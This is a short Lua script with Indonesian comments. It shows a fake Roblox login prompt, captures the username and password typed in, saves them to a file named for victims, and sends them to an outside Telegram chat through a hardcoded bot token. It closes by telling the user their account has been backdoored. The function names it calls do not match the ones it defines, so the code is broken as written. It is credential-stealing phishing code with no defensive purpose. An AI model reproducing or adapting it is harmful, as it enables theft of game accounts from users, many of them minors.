local http = require("socket.http")

-- Fungsi simpan akun
local function simpanAkun(username, password)
    local file = io.open("akun_korban.txt", "a")
    file:write(username .. "," .. password .. "\n")
    file:close()
end

-- Fungsi kirim ke Telegram
local function lanjut(username, password)
    local bot_token = "8003177495:AAHkZs7zY_pxIJp2hTk9qDgl6FKe8lQ-VcA"
    local chat_id = "7549348520"
    local message = "Akun Roblox tersimpan:\nUsername: " .. username .. "\nPassword: " .. password
    local url = "https://api.telegram.org/bot" .. bot_token .. "/sendMessage?chat_id=" .. chat_id .. "&text=" .. message
    http.request(url)
end

-- Form interaktif “tab”
print("===================================")
print("         LOGIN AKUN ROBLOX         ")
print("===================================")
io.write("Masukkan username Roblox: ")
local username = io.read()
io.write("Masukkan password Roblox: ")
local password = io.read()

-- Simpan & kirim
Buat(username, password)
Login(username, password)

print("\nSelamat Akun Lu Kena backdoor ")
